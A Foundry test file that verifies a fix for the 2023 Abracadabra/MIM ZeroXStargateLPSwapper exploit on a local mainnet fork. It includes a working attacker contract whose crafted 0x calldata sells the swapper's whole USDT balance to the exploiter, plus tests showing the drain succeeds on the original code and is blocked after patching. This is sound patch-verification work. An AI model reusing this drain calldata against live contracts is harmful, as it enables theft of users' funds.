// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Abracadabra / MIM ZeroXStargateLPSwapper exploit (June 2023).
//
// The fix (patch/fix.diff): swap() snapshots the swapper's underlying (USDT) balance before
// redeeming the Stargate LP and, after the relayed 0x call, requires the balance to be at least
// that snapshot again. The relayed calldata can sell what this call redeemed, but no longer the
// USDT the swapper already held. The patched runtime in
// patch/runtime/0xa5564a2d1190a141cac438c9fde686ac48a18a79.hex is the patched source
// (patch/src/...) compiled with the on-chain contract's exact compiler settings, immutables
// carried over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code
// the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-06-MIMSpell_exp -vv

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IDegenBoxP {
    function deposit(address token_, address from, address to, uint256 amount, uint256 share)
        external
        returns (uint256 amountOut, uint256 shareOut);
    function balanceOf(address token, address user) external view returns (uint256);
}

interface ISwapperP {
    function swap(
        address from,
        address to,
        address recipient,
        uint256 shareToMin,
        uint256 shareFrom,
        bytes calldata swapData
    ) external returns (uint256 extraShare, uint256 shareReturned);
}

IERC20P constant SUSDT = IERC20P(0x38EA452219524Bb87e18dE1C24D3bB59510BD783);
IERC20P constant MIM = IERC20P(0x99D8a9C45b2ecA8864373A26D1459e3Dff1e17F3);
IERC20P constant USDT = IERC20P(0xdAC17F958D2ee523a2206206994597C13D831ec7);
IDegenBoxP constant DEGENBOX = IDegenBoxP(0xd96f48665a1410C0cd669A88898ecA36B9Fc2cce);
ISwapperP constant SWAPPER = ISwapperP(0xa5564a2d1190a141CAC438c9fde686aC48a18A79);
address constant CURVE_POOL = 0x5a6A4D54456819380173272A5E8E9B9904BdF41B; // MIM-3CRV
address constant CURVE_LIQUIDITY_PROVIDER = 0x561B94454b65614aE3db0897B74303f4aCf7cc75;

function curveAuxData() pure returns (bytes memory) {
    bytes4 sel = bytes4(keccak256(bytes("exchange_underlying(int128,int128,uint256,uint256)")));
    return abi.encode(CURVE_POOL, sel, int128(3), int128(0)); // USDT (3) -> MIM (0)
}

function sellUsdtForMim(address recipient, uint256 sellAmount, uint256 minBuyAmount) pure returns (bytes memory) {
    return abi.encodeWithSignature(
        "sellToLiquidityProvider(address,address,address,address,uint256,uint256,bytes)",
        address(USDT),
        address(MIM),
        CURVE_LIQUIDITY_PROVIDER,
        recipient,
        sellAmount,
        minBuyAmount,
        curveAuxData()
    );
}

/// The attack from test/MIMSpell_exp.sol (testTransaction), moved into its own contract so it can
/// run against both versions. Same seed, same deposit, same crafted calldata, same swap() call.
contract MIMSpellAttacker {
    function run(address exploiter) external {
        SUSDT.approve(address(DEGENBOX), type(uint256).max);
        DEGENBOX.deposit(address(SUSDT), address(this), address(SWAPPER), 0, 2_400_000);
        bytes memory data = sellUsdtForMim(
            exploiter, // recipient: the attacker, not the swapper
            USDT.balanceOf(address(SWAPPER)), // sellAmount: the swapper's whole USDT balance
            16_716_883_658_670_000_000_000 // minBuyAmount
        );
        SWAPPER.swap(address(this), address(this), address(this), 0, 1_920_000, data);
    }
}

contract MIMSpellPatchTest is Test {
    address constant EXPLOITER = 0x9d4fD681AacBc49D79c6405C9aA70d1afd5aCCF3;
    string constant PATCHED_RUNTIME = "patch/runtime/0xa5564a2d1190a141cac438c9fde686ac48a18a79.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 17_521_638);
        vm.label(address(SWAPPER), "ZeroXStargateLPSwapper");
        vm.label(address(DEGENBOX), "DegenBox");
        vm.label(EXPLOITER, "Exploiter");
    }

    function _applyPatch() internal {
        vm.etch(address(SWAPPER), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attacker() internal returns (MIMSpellAttacker attacker) {
        attacker = new MIMSpellAttacker{salt: bytes32(uint256(0x5e11))}();
        deal(address(SUSDT), address(attacker), 3e6); // the PoC's 3 SUSDT seed
    }

    /// Control: on the original code the attacker drains the swapper's USDT into ~17,992 MIM.
    function test_vulnerable_exploitDrainsSwapperUsdt() public {
        MIMSpellAttacker attacker = _attacker();
        uint256 usdtBefore = USDT.balanceOf(address(SWAPPER));
        uint256 mimBefore = MIM.balanceOf(EXPLOITER);

        attacker.run(EXPLOITER);

        uint256 mimGained = MIM.balanceOf(EXPLOITER) - mimBefore;
        emit log_named_decimal_uint("vulnerable: swapper USDT before", usdtBefore, 6);
        emit log_named_decimal_uint("vulnerable: swapper USDT after", USDT.balanceOf(address(SWAPPER)), 6);
        emit log_named_decimal_uint("vulnerable: exploiter MIM gained", mimGained, 18);
        assertGt(mimGained, 17_900e18, "exploiter receives ~17,992 MIM");
        assertLt(USDT.balanceOf(address(SWAPPER)), 10e6, "swapper USDT drained");
    }

    /// Same attack against the patched code: swap() reverts, no MIM moves, the USDT stays.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        MIMSpellAttacker attacker = _attacker();
        uint256 usdtBefore = USDT.balanceOf(address(SWAPPER));
        uint256 mimBefore = MIM.balanceOf(EXPLOITER);

        vm.expectRevert(bytes("Swap spent swapper balance"));
        attacker.run(EXPLOITER);

        emit log_named_decimal_uint("patched: swapper USDT before", usdtBefore, 6);
        emit log_named_decimal_uint("patched: swapper USDT after", USDT.balanceOf(address(SWAPPER)), 6);
        emit log_named_decimal_uint("patched: exploiter MIM gained", MIM.balanceOf(EXPLOITER) - mimBefore, 18);
        assertEq(MIM.balanceOf(EXPLOITER), mimBefore, "exploiter gets no MIM");
        assertEq(USDT.balanceOf(address(SWAPPER)), usdtBefore, "swapper keeps its USDT");
    }

    /// The patched swapper still does its job: an honest swap of the redeemed USDT into MIM
    /// lands in DegenBox for the recipient, and the pre-existing USDT balance is untouched.
    function test_patched_honestSwapStillWorks() public {
        _applyPatch();
        address user = makeAddr("user");
        address recipient = makeAddr("recipient");
        deal(address(SUSDT), user, 1_000e6);
        // The local fork state is a sparse dump of the slots the exploit touched; the attack never
        // deposits MIM, so the swapper's MIM -> DegenBox allowance was not captured. Restore the
        // constructor's mim.approve(bentoBox, type(uint256).max); MIM never decrements a max allowance.
        vm.prank(address(SWAPPER));
        MIM.approve(address(DEGENBOX), type(uint256).max);

        vm.startPrank(user);
        SUSDT.approve(address(DEGENBOX), type(uint256).max);
        (, uint256 share) = DEGENBOX.deposit(address(SUSDT), user, address(SWAPPER), 1_000e6, 0);
        vm.stopPrank();

        uint256 usdtBefore = USDT.balanceOf(address(SWAPPER));
        // 1,000 LP redeems to slightly more than 1,000 USDT; sell exactly 1,000 USDT, MIM back to the swapper.
        bytes memory data = sellUsdtForMim(address(SWAPPER), 1_000e6, 990e18);
        (, uint256 shareReturned) = SWAPPER.swap(address(0), address(0), recipient, 0, share, data);

        emit log_named_decimal_uint("patched honest swap: MIM share to recipient", shareReturned, 18);
        emit log_named_decimal_uint(
            "patched honest swap: swapper USDT change", USDT.balanceOf(address(SWAPPER)) - usdtBefore, 6
        );
        assertGt(shareReturned, 0, "MIM deposited for the recipient");
        assertEq(DEGENBOX.balanceOf(address(MIM), recipient), shareReturned, "recipient credited in DegenBox");
        assertGe(USDT.balanceOf(address(SWAPPER)), usdtBefore, "pre-existing USDT untouched");
    }
}
